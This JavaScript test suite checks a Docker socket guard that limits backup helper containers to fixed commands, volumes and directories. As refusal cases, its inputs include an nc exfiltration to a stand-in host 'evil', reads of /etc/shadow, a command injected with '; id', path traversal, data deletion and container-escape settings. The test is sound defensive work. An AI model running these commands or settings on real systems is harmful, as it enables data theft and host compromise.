// "Back up now" in Settings (`src/services/settings/backups.mjs` -> `src/install/backup`) reads the state of Hindsight's container, dumps the head's and Hindsight's databases with an exec in their
// own containers (`mongodump`, `pg_dump`), reads volumes and writes the copy into the owner's directory, through throwaway containers of the services image. It stops and starts nothing:
// the fixture has no stop and no start of a project container, and a test below says so. The service holds no daemon
// socket of its own, so every call goes through the settings guard. The calls in the fixture are the ones the real docker CLI (29.5.3, API 1.54) sent to a recording proxy
// in front of a real daemon for the code of `backup/docker.mjs`, `backup/hindsight-db.mjs` and `backup/sink.mjs` (a state read, a volume read, a probe, a write, a rename, a discard, a listing,
// a prune, the two database execs): the bodies are the CLI's, the names and paths are replaced. An exec's start is a hijacked connection the proxy answered itself, so its stream is not recorded.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer, request } from "node:http";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { ContainerBrowserSchema } from "../browsers/config.mjs";
import { decide, serve, settingsOptionsFromEnv, settingsPolicyFromTenant } from "./docker-guard.mjs";
import { TARGET_COMMANDS, VOLUME_READ, targetArgs, volumeReadArgs } from "./backup/helper.mjs";
import { DUMP_COMMAND, POSTGRES_CLIENT_IMAGE, dumpStreamArgs } from "./backup/outside-db.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const FIXTURE = JSON.parse(readFileSync(join(HERE, "docker-guard.backup.fixture.json"), "utf8"));
const COPIES = "/mnt/offsite/vera-copies";
const IMAGE = "vera-services:latest";
const tmp = mkdtempSync(join(tmpdir(), "guard-backup-"));
const record = join(tmp, "backups.json");
writeFileSync(record, JSON.stringify({ dir: COPIES }));
const ENV = {
  DOCKER_GUARD_PROJECT: "vera",
  DOCKER_GUARD_IMAGES: `${IMAGE},vera-worker:latest,mongo:8.0.20`,
  DOCKER_GUARD_HEAD_IMAGE: "vera-librechat:proof",
  DOCKER_GUARD_BIND_ROOTS: "/srv/vera/admin:/srv/vera/home",
  DOCKER_GUARD_BACKUP_IMAGE: IMAGE,
  DOCKER_GUARD_BACKUP_RECORD: record,
  DOCKER_GUARD_BACKUP_DEFAULT_DIR: "/srv/vera/admin/backups",
  DOCKER_GUARD_BACKUP_KEEP_OUT: "/srv/vera/admin/.config/vera:/srv/vera/admin/.local/state/vera",
};
const tenant = { id: "vera", containerBrowser: ContainerBrowserSchema.parse({ secretFile: "m", voices: { chat: { port: 9391, egress: ["example.com"] } } }) };
const clone = (x) => JSON.parse(JSON.stringify(x));
const fresh = (env = ENV) => settingsPolicyFromTenant(tenant, settingsOptionsFromEnv(env));
const judge = (item, policy = fresh()) => {
  const url = new URL(item.url, "http://docker");
  return decide(policy, { method: item.method, path: url.pathname, query: url.searchParams, body: item.body });
};
const refusal = (verdict) => {
  assert.equal(verdict.allow, false, JSON.stringify(verdict));
  return verdict.reason;
};
/** The recorded create of a group (`read compose volume`, `target write+finish`, ...), the nth one, mutated, judged by a guard that has seen nothing else. */
const created = (label, mutate, nth = 0) => {
  const item = clone(FIXTURE.filter((f) => f.label === label && f.url.includes("/containers/create"))[nth]);
  mutate?.(item.body, item);
  return judge(item);
};

test("every call a backup made through the docker CLI is allowed, exactly as it sent it", () => {
  const policy = fresh();
  let pending = null;
  let allowed = 0;
  for (const item of FIXTURE) {
    if (item.refusedByGuard) continue;
    const path = new URL(item.url, "http://docker").pathname;
    // What `serve` remembers from the daemon's answer to a create (the id the later calls name the container by) and to an exec's create.
    const id = path.match(/^\/v[\d.]+\/(?:containers|exec)\/([0-9a-f]{64})\//)?.[1];
    if (id && pending) policy.ids.set(id, pending);
    if (/\/exec\/[0-9a-f]{64}\/start$/.test(path)) policy.execs.add(id);
    pending = path.endsWith("/containers/create") ? new URL(item.url, "http://docker").searchParams.get("name") : id ? null : pending;
    const verdict = judge(item, policy);
    assert.equal(verdict.allow, true, `${item.label}: ${item.method} ${item.url}: ${JSON.stringify(verdict)}`);
    allowed += 1;
  }
  assert.ok(allowed > 40, "the whole recorded backup, not a handful of its calls");
});

test("the helpers the code builds are the ones the guard was shown: a drift in an argument list is a refusal at the real daemon, so it fails here first", () => {
  const fields = (args) => {
    const at = (flag) => args[args.indexOf(flag) + 1];
    return { user: at("--user"), net: at("--network"), mount: at("--mount"), entrypoint: at("--entrypoint"), label: at("--label"), caps: args.filter((a, i) => args[i - 1] === "--cap-add") };
  };
  const read = fields(volumeReadArgs("vera_librechat-data", IMAGE));
  assert.deepEqual(read, { user: "0", net: "none", mount: "type=volume,src=vera_librechat-data,dst=/vol,readonly", entrypoint: "tar", label: "com.vera.backup=true", caps: ["DAC_READ_SEARCH"] });
  for (const id of Object.keys(TARGET_COMMANDS)) {
    const args = id === "remove" ? ["vera-vera-20261101T030000Z.asbk"] : TARGET_COMMANDS[id].args([]) ? [] : ["vera-vera-20261101T030000Z.asbk"];
    const built = targetArgs(COPIES, IMAGE, id, args);
    assert.deepEqual(fields(built), { user: "1000:1000", net: "none", mount: `type=bind,src=${COPIES},dst=/d`, entrypoint: "sh", label: "com.vera.backup=true", caps: [] }, id);
    assert.equal(built.includes("-i"), TARGET_COMMANDS[id].stdin, `${id} reads its input only when it is the write`);
  }
  assert.throws(() => targetArgs(COPIES, IMAGE, "write", ["../escape.asbk"]), /not a command/);
  assert.throws(() => targetArgs(COPIES, IMAGE, "shell", ["id"]), /not a command/);
});

test("a volume is read read-only, and only a volume of this project or one of this tenant's browser profiles", () => {
  assert.equal(created("read compose volume").allow, true);
  assert.equal(created("read browser volume").allow, true);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].Source = "other_librechat-data"; })), /neither this project's nor/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].Source = "vera-agent-logins"; })), /neither this project's nor/, "the agents' logins are a fixed name of the project, and not part of a copy");
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].Source = "vera-browser-other--chat--profile"; })), /neither this project's nor/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].Source = "vera_x/../../y"; })), /neither this project's nor/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].ReadOnly = false; })), /mounted read-only/);
  assert.match(refusal(created("read compose volume", (b) => { delete b.HostConfig.Mounts[0].ReadOnly; })), /mounted read-only/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].Target = "/"; })), /one volume at \/vol/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].Type = "bind"; b.HostConfig.Mounts[0].Source = "/etc"; })), /one volume at \/vol/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts[0].VolumeOptions = { DriverConfig: { Name: "local", Options: { device: "/", o: "bind" } } }; })), /mount field VolumeOptions/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.Mounts.push({ Type: "volume", Source: "vera_mongo-data", Target: "/other", ReadOnly: true }); })), /exactly one mount/);
});

test("the one bind is the directory the owner configured, read-write, and nothing else", () => {
  assert.equal(created("target write+finish").allow, true);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].Source = "/srv/vera/admin"; })), /the backup directory the owner configured/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].Source = "/"; })), /the backup directory the owner configured/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].Source = `${COPIES}/../..`; })), /the backup directory the owner configured/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts.push({ Type: "bind", Source: "/etc", Target: "/host" }); })), /exactly one mount/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Binds = ["/etc:/host"]; })), /host setting Binds is refused/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].Target = "/host"; })), /mounts the backup directory at \/d/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].Type = "volume"; b.HostConfig.Mounts[0].Source = "vera_librechat-data"; })), /mounts the backup directory at \/d/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].ReadOnly = true; b.HostConfig.Mounts[0].Type = "volume"; })), /mounts the backup directory/);
  assert.match(refusal(created("target write+finish", (b) => { b.HostConfig.Mounts[0].BindOptions = { Propagation: "rshared" }; })), /mount field BindOptions/);
});

test("the owner's directory is read from Settings' record at each call: a new one is the bind, the old one is not, and a directory a copy may not go to is no bind at all", () => {
  const dir = mkdtempSync(join(tmpdir(), "guard-backup-record-"));
  const file = join(dir, "backups.json");
  const policy = fresh({ ...ENV, DOCKER_GUARD_BACKUP_RECORD: file });
  const item = clone(FIXTURE.find((f) => f.label === "target probe" && f.url.includes("/containers/create")));
  try {
    // No record yet: the default directory.
    item.body.HostConfig.Mounts[0].Source = "/srv/vera/admin/backups";
    assert.equal(judge(item, policy).allow, true);
    writeFileSync(file, JSON.stringify({ dir: "/mnt/nas/copies" }));
    assert.match(refusal(judge(item, policy)), /the backup directory the owner configured/);
    item.body.HostConfig.Mounts[0].Source = "/mnt/nas/copies";
    assert.equal(judge(item, policy).allow, true);
    for (const bad of ["/etc/copies", "/", "relative", "/srv/vera/admin/.config/vera/backup", "/srv/vera/admin/.local/state/vera", "/mnt/a,readonly"]) {
      writeFileSync(file, JSON.stringify({ dir: bad }));
      item.body.HostConfig.Mounts[0].Source = bad;
      assert.match(refusal(judge(item, policy)), /not one a copy may go to/, bad);
    }
    writeFileSync(file, "{ not json");
    item.body.HostConfig.Mounts[0].Source = "/srv/vera/admin/backups";
    assert.equal(judge(item, policy).allow, true, "an unreadable record is the default directory, not an open door");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("a directory helper runs one of the fixed commands and no shell command of the caller's", () => {
  assert.equal(created("target list").allow, true);
  assert.match(refusal(created("target probe", (b) => { b.Cmd = ["-c", "cat /d/../etc/shadow", "sh"]; })), /fixed commands/);
  assert.match(refusal(created("target write+finish", (b) => { b.Cmd[1] += "; id"; })), /fixed commands/);
  assert.match(refusal(created("target write+finish", (b) => { b.Cmd[3] = "../../etc/cron.d/x"; })), /fixed commands/);
  assert.match(refusal(created("target write+finish", (b) => { b.Cmd[3] = "notes.txt"; })), /fixed commands/);
  assert.match(refusal(created("target write+finish", (b) => { b.Cmd.push("extra.asbk"); })), /fixed commands/);
  assert.match(refusal(created("target probe", (b) => { b.Cmd = ["-c", "touch /d/.vera-probe && rm -f /d/.vera-probe", "sh", "x"]; })), /fixed commands/);
  assert.match(refusal(created("target probe", (b) => { b.Cmd = ["-c", TARGET_COMMANDS.write.script, "sh", "vera-vera-20261101T030000Z.asbk"]; })), /fixed commands/, "the write reads stdin: without it the command is not the write");
  assert.match(refusal(created("target write+finish", (b) => { b.Cmd = ["-c", TARGET_COMMANDS.finish.script, "sh", "vera-vera-20261101T030000Z.asbk"]; })), /fixed commands/, "and a command that does not read stdin is not given it");
  assert.match(refusal(created("target probe", (b) => { b.Entrypoint = ["bash"]; })), /runs tar .* or sh/);
  assert.match(refusal(created("target probe", (b) => { b.Entrypoint = null; })), /runs tar .* or sh/);
  assert.match(refusal(created("read compose volume", (b) => { b.Cmd = ["-C", "/vol", "--to-command=sh", "-cf", "-", "--", "."]; })), /one tar command/);
  assert.match(refusal(created("read compose volume", (b) => { b.Entrypoint = ["sh"]; b.User = "1000:1000"; b.HostConfig.CapAdd = null; b.Cmd = ["-c", "tar -C /vol -cf - . | nc evil 1", "sh"]; })), /fixed commands/);
  // The restore's helpers (a volume emptied and unpacked, read-write) are the owner's command line, with the daemon's own socket: never through this guard.
  assert.match(refusal(created("read compose volume", (b) => { b.Entrypoint = ["sh"]; b.User = "0"; b.Cmd = ["-c", "find /vol -mindepth 1 -delete && tar -C /vol -xpf -", "sh", ""]; b.HostConfig.Mounts[0].ReadOnly = false; })), /runs as 1000:1000/, "a restore runs as root, which a directory helper never does");
});

test("no image but the install's services image, no network, no privilege, one capability, no other label, no other name", () => {
  const bad = (label, mutate) => refusal(created(label, mutate));
  assert.match(bad("read compose volume", (b) => { b.Image = "alpine"; }), /is not the install's services image/);
  assert.match(bad("target probe", (b) => { b.Image = "attacker/vera-services:latest"; }), /is not the install's services image/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.NetworkMode = "host"; }), /no network/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.NetworkMode = "vera_default"; }), /no network/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.Privileged = true; }), /privileged/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.CapAdd = ["CAP_SYS_ADMIN"]; }), /DAC_READ_SEARCH and no other/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.CapAdd = ["CAP_DAC_READ_SEARCH", "CAP_DAC_OVERRIDE"]; }), /DAC_READ_SEARCH and no other/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.CapAdd = null; }), /DAC_READ_SEARCH and no other/);
  assert.match(bad("target probe", (b) => { b.HostConfig.CapAdd = ["CAP_DAC_READ_SEARCH"]; }), /no capability/);
  assert.match(bad("target probe", (b) => { b.User = "0"; }), /runs as 1000:1000/);
  assert.match(bad("read compose volume", (b) => { b.User = "1000:1000"; }), /runs as root/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.CapDrop = []; }), /capability must be dropped/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.SecurityOpt = ["seccomp=unconfined"]; }), /no-new-privileges/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.ReadonlyRootfs = false; }), /read-only/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.PidMode = "host"; }), /host setting PidMode is refused/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.Devices = [{ PathOnHost: "/dev/sda", PathInContainer: "/dev/sda", CgroupPermissions: "rwm" }]; }), /host setting Devices is refused/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.VolumesFrom = ["vera-mongo"]; }), /host setting VolumesFrom is refused/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.PortBindings = { "80/tcp": [{ HostIp: "", HostPort: "80" }] }; }), /host setting PortBindings is refused/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.PortBindings = { "80/tcp": [{ HostIp: "", HostPort: "" }] }; }), /host setting PortBindings is refused/);
  assert.match(bad("read compose volume", (b) => { b.HostConfig.Tmpfs = { "/t": "" }; }), /host setting Tmpfs is refused/);
  assert.match(bad("read compose volume", (b) => { b.Env = ["X=1"]; }), /field Env must be empty/);
  assert.match(bad("read compose volume", (b) => { b.Tty = true; }), /field Tty must be empty/);
  assert.match(bad("read compose volume", (b) => { b.WorkingDir = "/"; }), /field WorkingDir must be empty/);
  assert.match(bad("read compose volume", (b) => { b.Labels = {}; }), /label com\.vera\.backup=true and no other/);
  assert.match(bad("read compose volume", (b) => { b.Labels["com.docker.compose.project"] = "vera"; }), /and no other/);
  assert.match(bad("read compose volume", (b) => { b.capdrop = []; }), /not spelt as one the backup sets/);
  assert.match(bad("read compose volume", (b) => { b.AttachStdin = true; }), /stdin is attached or not/);
  assert.match(bad("read compose volume", (b) => { b.OpenStdin = true; b.AttachStdin = true; b.StdinOnce = true; }), /takes no input/);
  const item = clone(FIXTURE.find((f) => f.label === "read compose volume" && f.url.includes("/containers/create")));
  for (const name of ["vera-backup-short", "vera-backup-0123456789abcdeg", "vera-backup-0123456789abcdef0", "vera-backup-0123456789ABCDEF", "backup-0123456789abcdef", "pwn"]) {
    assert.match(refusal(judge({ ...item, url: `/v1.54/containers/create?name=${name}` })), /is not a backup's|not one of this project's/, name);
  }
  assert.match(refusal(judge({ ...item, url: "/v1.54/containers/create" })), /is not a backup's|not one of this project's/);
  assert.match(refusal(judge(item, fresh({ ...ENV, DOCKER_GUARD_BACKUP_IMAGE: "" }))), /no backup image/, "a guard given no backup image starts none");
});

test("what a prior backup sent without a name or a label (a bind read of another host directory, a tar of it) is refused: Settings reads only what its own mounts hold", () => {
  const refused = FIXTURE.filter((f) => f.refusedByGuard);
  assert.equal(refused.length, 2);
  for (const item of refused) assert.match(refusal(judge(item)), /not one of this project's|is not a backup's/);
  const bound = clone(refused[1]);
  bound.url = "/v1.54/containers/create?name=vera-backup-0123456789abcdef";
  bound.body.Labels = { "com.vera.backup": "true" };
  Object.assign(bound.body, { User: "0", Cmd: VOLUME_READ });
  Object.assign(bound.body.HostConfig, { ReadonlyRootfs: true, CapAdd: ["CAP_DAC_READ_SEARCH"] });
  bound.body.HostConfig.Mounts = [{ Type: "bind", Source: "/srv/vera/home", Target: "/vol", ReadOnly: true }];
  assert.match(refusal(judge(bound)), /one volume at \/vol/, "even named and labelled, a read-only bind of a host directory is not a volume read");
});

test("a backup stops and starts nothing: no stop, start, restart or kill of a project container is among the calls it made", () => {
  const verbs = FIXTURE.filter((f) => !f.refusedByGuard).map((f) => new URL(f.url, "http://docker").pathname).filter((p) => /\/containers\/(?!create$)[^/]+\/(stop|restart|kill|pause)$/.test(p) || /\/containers\/vera-[a-z-]+\/start$/.test(p));
  assert.deepEqual(verbs, []);
  const execs = FIXTURE.filter((f) => /\/containers\/vera-[a-z-]+\/exec$/.test(f.url)).map((f) => `${f.url.split("/")[3]} ${f.body.Cmd[0] === "python3" ? f.body.Cmd[3] : f.body.Cmd[2].slice(0, 14)}`);
  assert.deepEqual(execs.sort(), ["vera-hindsight pg_dump", "vera-mongo exec mongodump"], "the two database dumps are execs in their own containers");
  assert.ok(FIXTURE.some((f) => f.label === "container state" && f.url.endsWith("/containers/vera-hindsight/json")), "the state of Hindsight is read");
});

test("the container list the guard answers is this tenant's browsers, by the harness's labels; the project's own list is unchanged and a list of everything is refused", () => {
  const list = { method: "GET", url: `/v1.54/containers/json?filters=${encodeURIComponent(JSON.stringify({ label: { "com.vera.browser.profile=chat": true, "com.vera.browser.tenant=vera": true } }))}` };
  assert.equal(judge(list).allow, true);
  const filters = (obj) => ({ method: "GET", url: `/v1.54/containers/json?filters=${encodeURIComponent(JSON.stringify({ label: obj }))}` });
  assert.equal(judge(filters({ "com.docker.compose.project=vera": true })).allow, true);
  assert.match(refusal(judge(filters({ "com.vera.browser.tenant=other": true }))), /filtered to this project's label/);
  assert.match(refusal(judge(filters({ "com.vera.browser.profile=chat": true }))), /filtered to this project's label/, "a profile name alone is every tenant's");
  assert.match(refusal(judge(filters({ "com.vera.browser.tenant=vera": true, "com.docker.compose.project=other": true }))), /filtered to this project's label/);
  assert.match(refusal(judge({ method: "GET", url: "/v1.54/containers/json?all=1" })), /filtered to this project's label/);
  assert.match(refusal(judge({ method: "GET", url: `${list.url}&all=1` })), /filtered to this project's label/);
});

test("a verb on a backup container is the label-checked set the CLI uses, and nothing else; other names are not claimed by it", () => {
  const name = "vera-backup-0123456789abcdef";
  const owns = { kind: "container", name, label: ["com.vera.backup", "true"], mutating: true };
  for (const [method, path] of [["POST", `/v1.54/containers/${name}/start`], ["POST", `/v1.54/containers/${name}/wait?condition=removed`], ["POST", `/v1.54/containers/${name}/kill?signal=15`], ["GET", `/v1.54/containers/${name}/json`], ["DELETE", `/v1.54/containers/${name}?force=1`]]) {
    assert.deepEqual(judge({ method, url: path }), { allow: true, owns }, `${method} ${path}`);
  }
  for (const [method, path] of [["POST", `/v1.54/containers/${name}/restart`], ["POST", `/v1.54/containers/${name}/exec`], ["POST", `/v1.54/containers/${name}/rename?name=vera-pages`], ["POST", `/v1.54/containers/${name}/update`], ["GET", `/v1.54/containers/${name}/archive?path=/`]]) {
    assert.match(refusal(judge({ method, url: path })), /is not a call the backup makes/, `${method} ${path}`);
  }
  // A container this guard saw created as a backup's is named by its id afterwards; one it did not see is judged as the project's, and the daemon's label read refuses it.
  const id = "b".repeat(64);
  const policy = fresh();
  assert.match(judge({ method: "POST", url: `/v1.54/containers/${id}/start` }, policy).reason, /bare id the guard could not resolve/);
  policy.ids.set(id, name);
  assert.deepEqual(judge({ method: "POST", url: `/v1.54/containers/${id}/start` }, policy), { allow: true, owns: { ...owns, name: id } });
  assert.equal(judge({ method: "POST", url: "/v1.54/containers/vera-mongo/stop" }).owns.label[0], "com.docker.compose.project");
});

test("at the daemon: a backup container is sent as the guard judged it, and a later verb on it is read for its label first", async () => {
  const dir = mkdtempSync(join(tmpdir(), "guard-backup-daemon-"));
  const upstream = join(dir, "daemon.sock");
  const id = "c".repeat(64);
  const other = "d".repeat(64);
  const seen = [];
  const daemon = createServer((req, res) => {
    const chunks = [];
    req.on("data", (c) => chunks.push(c));
    req.on("end", () => {
      seen.push({ call: `${req.method} ${req.url}`, body: chunks.length ? JSON.parse(Buffer.concat(chunks).toString()) : null });
      const m = req.url.match(/^\/containers\/([0-9a-f]{64})\/json$/);
      if (m) {
        res.writeHead(200, { "content-type": "application/json" });
        // `other` is a container of someone else that merely has an id: no label of the backup's.
        return res.end(JSON.stringify({ Name: "/x", Config: { Labels: m[1] === id ? { "com.vera.backup": "true" } : {} } }));
      }
      const isCreate = req.url.includes("/containers/create");
      res.writeHead(isCreate ? 201 : 204, { "content-type": "application/json" });
      res.end(isCreate ? JSON.stringify({ Id: id }) : "");
    });
  });
  await new Promise((r) => daemon.listen(upstream, r));
  const guardSocket = join(dir, "guard.sock");
  const logs = [];
  const guard = serve({ policy: fresh(), socket: guardSocket, upstream, log: (l) => logs.push(l) });
  await new Promise((r) => guard.once("listening", r));
  const call = (method, path, body) => new Promise((resolve, reject) => {
    const req = request({ socketPath: guardSocket, method, path, headers: { "content-type": "application/json" } }, (res) => { res.resume(); res.on("end", () => resolve(res.statusCode)); });
    req.on("error", reject);
    req.end(body ? JSON.stringify(body) : undefined);
  });
  try {
    const create = FIXTURE.find((f) => f.label === "target probe" && f.url.includes("/containers/create"));
    assert.equal(await call("POST", create.url, create.body), 201);
    assert.deepEqual(seen.at(-1).body, create.body, "what reached the daemon is the body that was judged");
    assert.ok(logs.some((l) => /allowed POST \/v1\.54\/containers\/create name=vera-backup-/.test(l)));
    // The id the daemon answered with is the guard's own record of the container: a verb on it is read for the label, and goes through.
    assert.equal(await call("POST", `/v1.54/containers/${id}/start`), 204);
    assert.ok(seen.some((s) => s.call === `GET /containers/${id}/json`));
    // An id the guard did not see made, with no label of the backup's, is refused after the read and never sent.
    const before = seen.length;
    assert.equal(await call("POST", `/v1.54/containers/${other}/start`), 403);
    assert.deepEqual(seen.slice(before).map((s) => s.call), [`GET /containers/${other}/json`]);
    // A shape the policy refuses never reaches the daemon.
    const evil = clone(create);
    evil.body.HostConfig.Mounts[0].Source = "/etc";
    assert.equal(await call("POST", evil.url, evil.body), 403);
    assert.ok(logs.some((l) => /refused POST .*containers\/create: the one bind is the backup directory the owner configured/.test(l)));
    assert.ok(!seen.slice(before).some((s) => s.call.includes("/containers/create")));
  } finally {
    guard.close();
    daemon.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test.after(() => rmSync(tmp, { recursive: true, force: true }));

/** The create of an outside database's dump: a recorded helper's body with what `dumpStreamArgs` sets instead. */
const dumpCreate = (mutate) => created("read compose volume", (b, item) => {
  item.url = item.url.replace(/name=[^&]+/, "name=vera-backup-0123456789abcdef");
  Object.assign(b, { Image: POSTGRES_CLIENT_IMAGE, User: "1000:1000", Entrypoint: ["pg_dump"], Cmd: [...DUMP_COMMAND], Env: ["PGHOST=db.example.test", "PGPASSWORD=x"], NetworkingConfig: { EndpointsConfig: { "vera-memory": {} } } });
  Object.assign(b.HostConfig, { NetworkMode: "vera-memory", CapAdd: null, Mounts: null });
  mutate?.(b);
});

test("the dump of an outside memory database is the one helper with a network, and nothing about it is free but the connection", () => {
  assert.ok(dumpStreamArgs().includes(POSTGRES_CLIENT_IMAGE));
  assert.equal(dumpCreate().allow, true, JSON.stringify(dumpCreate()));
  assert.match(refusal(dumpCreate((b) => { b.Image = IMAGE; })), /pinned Postgres client/);
  assert.match(refusal(dumpCreate((b) => { b.Cmd = [...DUMP_COMMAND, "--file=/tmp/x"]; })), /one pg_dump command/);
  assert.match(refusal(dumpCreate((b) => { b.HostConfig.NetworkMode = "host"; })), /attached to vera-memory and nothing else/);
  assert.match(refusal(dumpCreate((b) => { b.NetworkingConfig.EndpointsConfig.other = {}; })), /attached to vera-memory and nothing else/);
  assert.match(refusal(dumpCreate((b) => { b.HostConfig.Mounts = [{ Type: "volume", Source: "vera_librechat-data", Target: "/vol" }]; })), /mounts nothing/);
  assert.match(refusal(dumpCreate((b) => { b.User = "0"; })), /runs as 1000:1000/);
  assert.match(refusal(dumpCreate((b) => { b.Env.push("LD_PRELOAD=/x.so"); })), /LD_PRELOAD is not one/);
  assert.match(refusal(created("read compose volume", (b) => { b.HostConfig.NetworkMode = "vera-memory"; })), /has no network/, "no other helper gets one");
});
